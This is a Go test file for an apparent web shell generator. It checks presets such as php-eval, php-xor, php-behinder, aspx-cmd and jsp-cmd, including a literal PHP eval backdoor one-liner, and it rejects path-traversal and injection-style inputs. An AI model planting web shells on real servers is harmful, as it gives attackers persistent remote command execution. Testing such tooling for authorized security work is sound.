package webshell

import (
	"strings"
	"testing"
)

func TestPresetsCatalog(t *testing.T) {
	presets := Presets()
	if len(presets) != len(presetList) {
		t.Fatalf("Presets() = %d, want %d", len(presets), len(presetList))
	}
	seen := map[string]bool{}
	for _, p := range presets {
		if p.Key == "" || p.Name == "" || p.Language == "" || p.Ext == "" || p.Protocol == "" {
			t.Errorf("incomplete preset: %+v", p)
		}
		if seen[p.Key] {
			t.Errorf("duplicate preset key %q", p.Key)
		}
		seen[p.Key] = true
		if got, ok := FindPreset(p.Key); !ok || got.Key != p.Key {
			t.Errorf("FindPreset(%q) = %+v, %v", p.Key, got, ok)
		}
		if _, ok := presetBodies[p.Key]; !ok {
			t.Errorf("preset %q has no template body", p.Key)
		}
	}
	if _, ok := FindPreset("does-not-exist"); ok {
		t.Error("FindPreset accepted an unknown key")
	}
}

func TestGenerateEveryPreset(t *testing.T) {
	for _, p := range Presets() {
		password := p.Param
		if password == "" {
			password = "testpass"
		}
		gen, err := Generate(GenerateRequest{Preset: p.Key, Password: password, Key: "testkey"})
		if err != nil {
			t.Fatalf("Generate(%s): %v", p.Key, err)
		}
		if gen.Filename != p.Key+"."+p.Ext {
			t.Errorf("%s: filename = %q", p.Key, gen.Filename)
		}
		if gen.Language != p.Language || gen.Tool != p.Tool || gen.Protocol != p.Protocol {
			t.Errorf("%s: metadata = %+v", p.Key, gen)
		}
		body := string(gen.Content)
		if strings.Contains(body, "{{password}}") || strings.Contains(body, "{{key") {
			t.Errorf("%s: unresolved placeholder in body:\n%s", p.Key, body)
		}
		if !strings.Contains(body, "<?") && !strings.Contains(body, "<%") {
			t.Errorf("%s: body does not look like a server template", p.Key)
		}
		if p.Key != "php-behinder" && !strings.Contains(body, p.Param) {
			t.Errorf("%s: body does not mention parameter %q", p.Key, p.Param)
		}
		if p.NeedsKey && !strings.Contains(body, Key16("testkey")) {
			t.Errorf("%s: body missing explicit test key", p.Key)
		}
		if gen.Notes == "" {
			t.Errorf("%s: empty notes", p.Key)
		}
	}
}

func TestGenerateCustomPasswordAndKey(t *testing.T) {
	gen, err := Generate(GenerateRequest{Preset: "php-eval", Password: "p@ss_2026", Filename: "one.php"})
	if err != nil {
		t.Fatalf("Generate: %v", err)
	}
	if gen.Param != "p@ss_2026" {
		t.Errorf("Param = %q", gen.Param)
	}
	if !strings.Contains(string(gen.Content), `$_POST['p@ss_2026']`) {
		t.Errorf("body did not use password: %s", gen.Content)
	}
	if gen.Filename != "one.php" {
		t.Errorf("Filename = %q", gen.Filename)
	}

	gen, err = Generate(GenerateRequest{Preset: "php-xor", Password: "pass", Key: "0123456789abcdef"})
	if err != nil {
		t.Fatalf("Generate xor: %v", err)
	}
	if !strings.Contains(string(gen.Content), "$k='0123456789abcdef'") {
		t.Errorf("xor body missing key: %s", gen.Content)
	}
	if !strings.Contains(gen.Notes, "0123456789abcdef") {
		t.Errorf("notes missing key: %q", gen.Notes)
	}

	if _, err := Generate(GenerateRequest{Preset: "aspx-cmd", Password: "pass", Filename: "noext"}); err != nil {
		t.Fatalf("Generate noext: %v", err)
	}
}

func TestGenerateRejectsBadInput(t *testing.T) {
	cases := []GenerateRequest{
		{Preset: "nope"},
		{Preset: "php-eval", Password: "bad' OR 1"},
		{Preset: "php-eval", Password: strings.Repeat("a", 65)},
		{Preset: "php-eval", Filename: "../evil.php"},
		{Preset: "php-eval", Filename: "dir/evil.php"},
		{Preset: "php-eval", Filename: "bad$name.php"},
		{Preset: "php-eval", Filename: "trailing."},
		{Preset: "php-eval", Key: "bad key with spaces"},
		{Preset: "php-eval", Language: "perl"},
		{Preset: "php-eval", Protocol: "rot13"},
		{},
	}
	for i, req := range cases {
		if _, err := Generate(req); err == nil {
			t.Errorf("case %d: expected error for %+v", i, req)
		}
	}
}

func TestGenerateCustomTemplate(t *testing.T) {
	gen, err := Generate(GenerateRequest{
		Template: `<?php $p='{{password}}';$k='{{key}}';eval($_POST[$p]);?>`,
		Password: "alpha",
		Key:      "k",
	})
	if err != nil {
		t.Fatalf("Generate template: %v", err)
	}
	body := string(gen.Content)
	if !strings.Contains(body, "$p='alpha'") {
		t.Errorf("password not substituted: %s", body)
	}
	if !strings.Contains(body, "$k='kkkkkkkkkkkkkkkk'") {
		t.Errorf("key not normalised to 16 bytes: %s", body)
	}
	if gen.Filename != "shell.php" || gen.Protocol != ProtoRaw || gen.Param != "alpha" || gen.Tool != "custom" {
		t.Errorf("unexpected metadata: %+v", gen)
	}

	// A preset only supplies defaults for fields the caller left empty.
	gen, err = Generate(GenerateRequest{Preset: "jsp-cmd", Password: "pass", Template: `<% out.print("{{password}}"); %>`, Language: ""})
	if err != nil {
		t.Fatalf("Generate preset+template: %v", err)
	}
	if gen.Language != LangJSP || gen.Protocol != ProtoCmd || gen.Param != "pass" {
		t.Errorf("preset defaults not applied: %+v", gen)
	}
	if string(gen.Content) != `<% out.print("pass"); %>` {
		t.Errorf("content = %q", gen.Content)
	}
}

func TestKey16(t *testing.T) {
	if got := Key16(""); got != "" {
		t.Errorf("empty key = %q", got)
	}
	if got := Key16("abc"); got != "abcabcabcabcabca" {
		t.Errorf("short key = %q", got)
	}
	if got := Key16("0123456789abcdefXYZ"); got != "0123456789abcdef" {
		t.Errorf("long key = %q", got)
	}
	if got := Key16("0123456789abcdef"); got != "0123456789abcdef" {
		t.Errorf("16-byte key changed: %q", got)
	}
}

func TestDefaultExecTemplate(t *testing.T) {
	if got := DefaultExecTemplate(LangPHP); !strings.Contains(got, "{{b64}}") {
		t.Errorf("php template = %q", got)
	}
	if got := DefaultExecTemplate(LangASP); !strings.Contains(got, "{{cmd_asp}}") {
		t.Errorf("asp template = %q", got)
	}
	if got := DefaultExecTemplate(LangASPX); !strings.Contains(got, "{{js}}") {
		t.Errorf("aspx template = %q", got)
	}
	if got := DefaultExecTemplate("unknown"); !strings.Contains(got, "{{b64}}") {
		t.Errorf("unknown language should fall back to php: %q", got)
	}
}
